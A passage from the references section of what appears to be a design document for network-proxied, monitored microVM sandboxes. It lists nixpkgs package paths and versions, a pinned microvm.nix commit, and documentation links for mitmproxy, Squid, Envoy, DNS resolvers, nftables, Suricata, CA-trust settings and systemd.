  - `pkgs/by-name/ul/ulogd/package.nix` (`v2.0.9`, no `jansson`), `nixos/modules/services/logging/ulogd.nix`
  - `pkgs/by-name/su/suricata/package.nix` (`v8.0.3`), `nixos/modules/services/networking/suricata/default.nix`
  - `pkgs/by-name/sq/squid/package.nix` (`v7.6`, `--with-openssl --enable-ssl-crtd`), `nixos/modules/services/networking/squid.nix`
  - `pkgs/by-name/en/envoy/package.nix` (`v1.36.10`), `nixos/modules/services/networking/envoy.nix`
  - `pkgs/by-name/un/unbound/package.nix` (`v1.26.2`), `nixos/modules/services/networking/unbound.nix`
  - `pkgs/by-name/co/coredns/package.nix` (`v1.14.7`), `nixos/modules/services/networking/coredns.nix`
  - `pkgs/by-name/co/conntrack-tools/package.nix` (`v1.4.8`), `pkgs/by-name/ze/zeek/package.nix` (`v8.0.10`)
  - `nixos/modules/security/ca.nix`, `nixos/modules/config/networking.nix`, `nixos/modules/services/system/nix-daemon.nix`
- Locked `microvm.nix` (`194a254693f49af939a2b53d04982bd4b276fdb3`):
  - [`nixos-modules/microvm/options.nix`](https://github.com/microvm-nix/microvm.nix/blob/194a254693f49af939a2b53d04982bd4b276fdb3/nixos-modules/microvm/options.nix) (`microvm.socket` default `"${hostName}.sock"`)
  - [`lib/runners/cloud-hypervisor.nix`](https://github.com/microvm-nix/microvm.nix/blob/194a254693f49af939a2b53d04982bd4b276fdb3/lib/runners/cloud-hypervisor.nix)

### External Primary Documentation & Specifications
- **mitmproxy:**
  - [Proxy Modes](https://docs.mitmproxy.org/stable/concepts/modes/)
  - [Transparent Proxying](https://docs.mitmproxy.org/stable/howto/transparent/)
  - [Addons Overview](https://docs.mitmproxy.org/stable/addons/overview/) & [Certificates](https://docs.mitmproxy.org/stable/concepts/certificates/)
  - Source hooks & platform implementation: [`mitmproxy/hooks.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/hooks.py), [`mitmproxy/proxy/layers/http/_hooks.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/proxy/layers/http/_hooks.py), [`mitmproxy/proxy/layers/tls.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/proxy/layers/tls.py), [`mitmproxy/platform/linux.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/platform/linux.py), [`mitmproxy/addons/proxyserver.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/addons/proxyserver.py), [`mitmproxy/flow.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/flow.py), [`mitmproxy/tcp.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/tcp.py)
- **Alternative Proxies:**
  - [Squid SslPeekAndSplice](https://wiki.squid-cache.org/Features/SslPeekAndSplice)
  - [Envoy Dynamic Forward Proxy HTTP Filter](https://www.envoyproxy.io/docs/envoy/latest/configuration/http/http_filters/dynamic_forward_proxy_filter) & [External Authorization (`ext_authz`)](https://www.envoyproxy.io/docs/envoy/latest/configuration/http/http_filters/ext_authz_filter)
  - [Stripe Smokescreen](https://github.com/stripe/smokescreen/blob/master/README.md)
- **CA Trust & Tooling Behavior:**
  - [Claude Code Network Configuration](https://code.claude.com/docs/en/network-config)
  - [Nix Configuration Reference (`ssl-cert-file`, `NIX_SSL_CERT_FILE`, `SSL_CERT_FILE`)](https://nix.dev/manual/nix/latest/command-ref/conf-file.html)
  - [Node.js CLI (`NODE_EXTRA_CA_CERTS`, `--use-system-ca`)](https://nodejs.org/api/cli.html)
  - [curl Manpage (`CURL_CA_BUNDLE`, `--pinnedpubkey`)](https://curl.se/docs/manpage.html)
  - [Git `git-config` (`http.sslCAInfo`, `GIT_SSL_CAINFO`)](https://git-scm.com/docs/git-config)
  - [Python `requests` SSL Verification](https://requests.readthedocs.io/en/latest/user/advanced/#ssl-cert-verification) & [pip HTTPS Certificates (`PIP_CERT`)](https://pip.pypa.io/en/stable/topics/https-certificates/)
  - [Rust Cargo Configuration (`http.cainfo`, `CARGO_HTTP_CAINFO`)](https://doc.rust-lang.org/cargo/reference/config.html) & [`rustls-native-certs`](https://github.com/rustls/rustls-native-certs)
  - [npm Configuration (`cafile`)](https://docs.npmjs.com/cli/v10/using-npm/config)
- **DNS, Netfilter, IDS & Kernel:**
  - [dnsmasq(8) Manual (`--nftset`, `--log-queries`, `--bind-interfaces`)](https://thekelleys.org.uk/dnsmasq/docs/dnsmasq-man.html)
  - [Unbound `unbound.conf(5)` (`dnstap`, `rpz`, `log-queries`)](https://nlnetlabs.nl/documentation/unbound/unbound.conf/)
  - [CoreDNS `log` Plugin](https://coredns.io/plugins/log/) & [CoreDNS `acl` Plugin](https://coredns.io/plugins/acl/)
  - [nftables Wiki: Quotas](https://wiki.nftables.org/wiki-nftables/index.php/Quotas), [Logging traffic (`NFLOG`)](https://wiki.nftables.org/wiki-nftables/index.php/Logging_traffic), [Matching packet metainformation (`meta skuid`)](https://wiki.nftables.org/wiki-nftables/index.php/Matching_packet_metainformation)
  - [conntrack(8) Manual](https://man7.org/linux/man-pages/man8/conntrack.8.html) & [Linux Kernel `nf_conntrack` sysctls (`nf_conntrack_acct`)](https://docs.kernel.org/networking/nf_conntrack-sysctl.html)
  - [Suricata Linux IPS (`af-packet` & `NFQUEUE`)](https://docs.suricata.io/en/latest/ips/setting-up-ipsinline-for-linux.html) & [EVE JSON Output](https://docs.suricata.io/en/latest/output/eve/eve-json-output.html)
  - [Linux Kernel BPF Documentation](https://docs.kernel.org/bpf/index.html) & [TUN/TAP Driver Documentation](https://docs.kernel.org/networking/tuntap.html)
  - RFCs: [RFC 7858 (DoT)](https://www.rfc-editor.org/rfc/rfc7858), [RFC 8484 (DoH)](https://www.rfc-editor.org/rfc/rfc8484), [RFC 9000 (QUIC)](https://www.rfc-editor.org/rfc/rfc9000)
- **VM Lifecycle & Token Revocation:**
  - [GitHub REST API: Revoke an installation access token (`DELETE /installation/token`)](https://docs.github.com/en/rest/apps/installations#revoke-an-installation-access-token)
  - [Cloud Hypervisor OpenAPI Specification (`cloud-hypervisor.yaml`)](https://github.com/cloud-hypervisor/cloud-hypervisor/blob/main/vmm/src/api/openapi/cloud-hypervisor.yaml)
  - [systemd.exec(5) (`NetworkNamespacePath=`)](https://www.freedesktop.org/software/systemd/man/latest/systemd.exec.html), [systemd.kill(5) (`KillMode=`)](https://www.freedesktop.org/software/systemd/man/latest/systemd.kill.html), [systemctl(1) (`systemctl kill`)](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html)
